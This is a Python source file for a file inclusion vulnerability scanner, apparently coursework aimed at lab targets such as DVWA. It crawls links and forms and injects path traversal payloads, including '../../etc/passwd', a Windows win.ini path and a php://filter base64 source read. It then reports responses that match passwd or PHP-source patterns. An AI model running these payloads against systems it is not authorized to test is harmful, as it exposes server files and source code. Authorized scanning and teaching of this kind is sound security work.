#!/usr/bin/env python3
"""
Procedural local/authorized file inclusion scanner.

It crawls links and forms from a starting URL, injects file-inclusion payloads
into query/form parameters, and reports parameters whose responses contain
clear inclusion evidence.
"""

from html.parser import HTMLParser
from http.cookiejar import CookieJar
from urllib import error, parse, request
import argparse
import json
import re
import sys
import time


DEFAULT_PAYLOADS = [
    "../secrets/local_secret.txt",
    "../../secrets/local_secret.txt",
    "../../../secrets/local_secret.txt",
    "../../../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../../../etc/passwd",
    "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "C:\\Windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
]

DEFAULT_MARKERS = [
    "LOCAL_LFI_MARKER_2026",
]

EVIDENCE_PATTERNS = [
    ("unix_passwd", re.compile(r"root:[^:\r\n]*:0:0:", re.IGNORECASE)),
    ("windows_win_ini", re.compile(r"\[(fonts|extensions|mci extensions)\]", re.IGNORECASE)),
    ("php_source_filter", re.compile(r"PD9waHA|Pz4=", re.IGNORECASE)),
]

SKIP_PARAM_NAMES = {
    "csrf",
    "csrf_token",
    "_csrf",
    "token",
    "user_token",
    "session",
    "phpsessid",
    "submit",
    "login",
}


class PageParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links = []
        self.forms = []
        self.current_form = None

    def handle_starttag(self, tag, attrs):
        attr = dict(attrs)
        tag = tag.lower()
        if tag == "a":
            href = attr.get("href", "").strip()
            if href:
                self.links.append(href)
            return

        if tag == "form":
            self.current_form = {
                "method": attr.get("method", "GET").upper(),
                "action": attr.get("action", ""),
                "fields": [],
            }
            return

        if self.current_form is None:
            return

        if tag in ("input", "textarea", "select", "button"):
            name = attr.get("name", "").strip()
            if not name:
                return
            self.current_form["fields"].append(
                {
                    "name": name,
                    "value": attr.get("value", ""),
                    "type": attr.get("type", "text").lower(),
                    "tag": tag,
                }
            )

    def handle_endtag(self, tag):
        if tag.lower() == "form" and self.current_form is not None:
            self.forms.append(self.current_form)
            self.current_form = None


def parse_args():
    parser = argparse.ArgumentParser(
        description="Scan an authorized web target for file inclusion vulnerabilities."
    )
    parser.add_argument("target", nargs="?", help="Start URL, for example http://127.0.0.1:8090/")
    parser.add_argument("--max-depth", type=int, default=1, help="Crawl depth, default: 1")
    parser.add_argument("--timeout", type=float, default=8.0, help="HTTP timeout seconds")
    parser.add_argument("--delay", type=float, default=0.0, help="Delay between test requests")
    parser.add_argument("--cookie", default="", help="Raw Cookie header, useful for DVWA sessions")
    parser.add_argument("--payload-file", default="", help="Optional payload file, one payload per line")
    parser.add_argument("--marker", action="append", default=[], help="Extra evidence marker")
    parser.add_argument("--max-tests", type=int, default=300, help="Stop after this many test requests")
    parser.add_argument("--json-out", default="", help="Write findings to a JSON file")
    parser.add_argument("--dvwa-login", action="store_true", help="Log in to DVWA before scanning")
    parser.add_argument("--username", default="admin", help="DVWA username")
    parser.add_argument("--password", default="password", help="DVWA password")
    parser.add_argument(
        "--dvwa-security",
        choices=["low", "medium", "high", "impossible"],
        default="low",
        help="Set DVWA security level after login",
    )
    return parser.parse_args()


def interactive_target(args):
    if args.target:
        return args.target
    print("File Inclusion Vulnerability Scanner")
    target = input("Target URL: ").strip()
    if not target:
        print("A target URL is required.")
        sys.exit(2)
    depth = input("Crawl depth [1]: ").strip()
    if depth:
        args.max_depth = int(depth)
    cookie = input("Cookie header, optional: ").strip()
    if cookie:
        args.cookie = cookie
    return target


def build_opener():
    jar = CookieJar()
    return request.build_opener(request.HTTPCookieProcessor(jar))


def make_headers(cookie):
    headers = {
        "User-Agent": "CourseLfiScanner/1.0",
        "Accept": "text/html,text/plain,*/*",
    }
    if cookie:
        headers["Cookie"] = cookie
    return headers


def decode_body(response):
    raw = response.read()
    charset = "utf-8"
    content_type = response.headers.get("Content-Type", "")
    match = re.search(r"charset=([A-Za-z0-9_.-]+)", content_type)
    if match:
        charset = match.group(1)
    try:
        return raw.decode(charset, errors="replace")
    except LookupError:
        return raw.decode("utf-8", errors="replace")


def http_request(opener, method, url, data, headers, timeout):
    body = None
    if data is not None:
        body = parse.urlencode(data, doseq=True).encode("utf-8")
    req = request.Request(url, data=body, headers=headers, method=method.upper())
    if body is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")

    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.geturl(), decode_body(resp)
    except error.HTTPError as exc:
        return exc.code, exc.geturl(), decode_body(exc)
    except (error.URLError, TimeoutError) as exc:
        return 0, url, "REQUEST_ERROR: %s" % exc


def parse_page(html):
    parser = PageParser()
    parser.feed(html)
    return parser.links, parser.forms


def same_site(url_a, url_b):
    a = parse.urlparse(url_a)
    b = parse.urlparse(url_b)
    return a.scheme == b.scheme and a.netloc == b.netloc


def normalize_url(base, value):
    joined = parse.urljoin(base, value)
    parsed = parse.urlparse(joined)
    return parse.urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, parsed.query, ""))


def candidate_from_url(url, source):
    parsed = parse.urlparse(url)
    params = parse.parse_qs(parsed.query, keep_blank_values=True)
    if not params:
        return None
    return {
        "kind": "link",
        "method": "GET",
        "url": url,
        "params": params,
        "source": source,
    }


def candidate_from_form(form, page_url):
    action = normalize_url(page_url, form.get("action", "") or page_url)
    fields = [field for field in form.get("fields", []) if field.get("name")]
    if not fields:
        return None
    return {
        "kind": "form",
        "method": form.get("method", "GET").upper(),
        "url": action,
        "fields": fields,
        "source": page_url,
    }


def crawl(opener, start_url, headers, max_depth, timeout):
    queue = [(start_url, 0)]
    seen = set()
    candidates = []

    while queue:
        url, depth = queue.pop(0)
        if url in seen or depth > max_depth:
            continue
        seen.add(url)

        status, final_url, body = http_request(opener, "GET", url, None, headers, timeout)
        if status == 0:
            continue

        link_candidate = candidate_from_url(final_url, url)
        if link_candidate:
            candidates.append(link_candidate)

        links, forms = parse_page(body)
        for form in forms:
            candidate = candidate_from_form(form, final_url)
            if candidate:
                candidates.append(candidate)

        for href in links:
            next_url = normalize_url(final_url, href)
            if same_site(start_url, next_url):
                if depth < max_depth and next_url not in seen:
                    queue.append((next_url, depth + 1))

    return dedupe_candidates(candidates)


def dedupe_candidates(candidates):
    unique = []
    seen = set()
    for item in candidates:
        if item["kind"] == "link":
            names = tuple(sorted(item["params"].keys()))
        else:
            names = tuple(sorted(field["name"] for field in item["fields"]))
        key = (item["kind"], item["method"], item["url"], names)
        if key not in seen:
            seen.add(key)
            unique.append(item)
    return unique


def load_payloads(path):
    payloads = list(DEFAULT_PAYLOADS)
    if not path:
        return payloads
    with open(path, "r", encoding="utf-8") as handle:
        for line in handle:
            value = line.strip()
            if value and not value.startswith("#"):
                payloads.append(value)
    return list(dict.fromkeys(payloads))


def is_testable_param(name, field_type="text"):
    lowered = name.lower()
    if lowered in SKIP_PARAM_NAMES:
        return False
    if field_type in {"submit", "button", "reset", "password", "file"}:
        return False
    return True


def build_link_request(candidate, param_name, payload):
    parsed = parse.urlparse(candidate["url"])
    query = parse.parse_qs(parsed.query, keep_blank_values=True)
    query[param_name] = [payload]
    new_query = parse.urlencode(query, doseq=True)
    target_url = parse.urlunparse(
        (parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, "")
    )
    return "GET", target_url, None


def build_form_request(candidate, param_name, payload):
    data = {}
    for field in candidate["fields"]:
        name = field["name"]
        if name not in data:
            data[name] = field.get("value", "")
    data[param_name] = payload

    if candidate["method"] == "POST":
        return "POST", candidate["url"], data

    parsed = parse.urlparse(candidate["url"])
    existing = parse.parse_qs(parsed.query, keep_blank_values=True)
    existing.update({key: [value] for key, value in data.items()})
    new_query = parse.urlencode(existing, doseq=True)
    target_url = parse.urlunparse(
        (parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, "")
    )
    return "GET", target_url, None


def detect_evidence(body, markers):
    for marker in markers:
        if marker and marker in body:
            return "custom_marker", make_snippet(body, marker)

    for name, pattern in EVIDENCE_PATTERNS:
        match = pattern.search(body)
        if match:
            return name, make_snippet(body, match.group(0))

    return None, ""


def make_snippet(text, needle):
    index = text.find(needle)
    if index < 0:
        index = 0
    start = max(index - 60, 0)
    end = min(index + len(needle) + 120, len(text))
    snippet = text[start:end]
    return re.sub(r"\\s+", " ", snippet).strip()


def scan_candidate(opener, candidate, payloads, markers, headers, timeout, delay, max_tests, counter):
    findings = []
    if candidate["kind"] == "link":
        test_params = [
            name for name in candidate["params"].keys() if is_testable_param(name)
        ]
    else:
        test_params = [
            field["name"]
            for field in candidate["fields"]
            if is_testable_param(field["name"], field.get("type", "text"))
        ]

    for param_name in test_params:
        for payload in payloads:
            if counter[0] >= max_tests:
                return findings
            counter[0] += 1
            if candidate["kind"] == "link":
                method, url, data = build_link_request(candidate, param_name, payload)
            else:
                method, url, data = build_form_request(candidate, param_name, payload)

            status, final_url, body = http_request(opener, method, url, data, headers, timeout)
            evidence, snippet = detect_evidence(body, markers)
            if evidence:
                findings.append(
                    {
                        "source": candidate["source"],
                        "kind": candidate["kind"],
                        "method": method,
                        "url": final_url,
                        "parameter": param_name,
                        "payload": payload,
                        "status": status,
                        "evidence": evidence,
                        "snippet": snippet,
                    }
                )
                break
            if delay:
                time.sleep(delay)
    return findings


def find_hidden_value(forms, name):
    for form in forms:
        for field in form.get("fields", []):
            if field["name"] == name:
                return field.get("value", "")
    return ""


def login_dvwa(opener, base_url, username, password, security, headers, timeout):
    root = "%s://%s/" % (parse.urlparse(base_url).scheme, parse.urlparse(base_url).netloc)
    login_url = parse.urljoin(root, "login.php")
    status, _, body = http_request(opener, "GET", login_url, None, headers, timeout)
    if status == 0:
        print("[!] DVWA login page is not reachable.")
        return False

    _, forms = parse_page(body)
    token = find_hidden_value(forms, "user_token")
    data = {
        "username": username,
        "password": password,
        "Login": "Login",
    }
    if token:
        data["user_token"] = token
    status, _, body = http_request(opener, "POST", login_url, data, headers, timeout)
    if "logout.php" not in body and status not in (200, 302):
        print("[!] DVWA login did not look successful.")
        return False

    security_url = parse.urljoin(root, "security.php")
    status, _, body = http_request(opener, "GET", security_url, None, headers, timeout)
    if status == 0:
        return True
    _, forms = parse_page(body)
    token = find_hidden_value(forms, "user_token")
    data = {"security": security, "seclev_submit": "Submit"}
    if token:
        data["user_token"] = token
    http_request(opener, "POST", security_url, data, headers, timeout)
    return True


def print_findings(findings, candidate_count, test_count):
    print("\nScan summary")
    print("  Candidates: %d" % candidate_count)
    print("  Test requests: %d" % test_count)
    print("  Findings: %d" % len(findings))

    if not findings:
        print("\nResult: no clear file inclusion evidence was found.")
        return

    print("\nVulnerable links/forms")
    for index, finding in enumerate(findings, 1):
        print("\n[%d] %s %s" % (index, finding["method"], finding["url"]))
        print("    Source: %s" % finding["source"])
        print("    Parameter: %s" % finding["parameter"])
        print("    Payload: %s" % finding["payload"])
        print("    Evidence: %s" % finding["evidence"])
        print("    Snippet: %s" % finding["snippet"])


def main():
    args = parse_args()
    target = interactive_target(args)
    headers = make_headers(args.cookie)
    payloads = load_payloads(args.payload_file)
    markers = DEFAULT_MARKERS + args.marker
    opener = build_opener()

    if args.dvwa_login:
        login_dvwa(opener, target, args.username, args.password, args.dvwa_security, headers, args.timeout)

    candidates = crawl(opener, target, headers, args.max_depth, args.timeout)
    counter = [0]
    findings = []
    for candidate in candidates:
        findings.extend(
            scan_candidate(
                opener,
                candidate,
                payloads,
                markers,
                headers,
                args.timeout,
                args.delay,
                args.max_tests,
                counter,
            )
        )
        if counter[0] >= args.max_tests:
            break

    print_findings(findings, len(candidates), counter[0])

    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump(findings, handle, indent=2, ensure_ascii=False)
        print("\nJSON written to %s" % args.json_out)


if __name__ == "__main__":
    main()
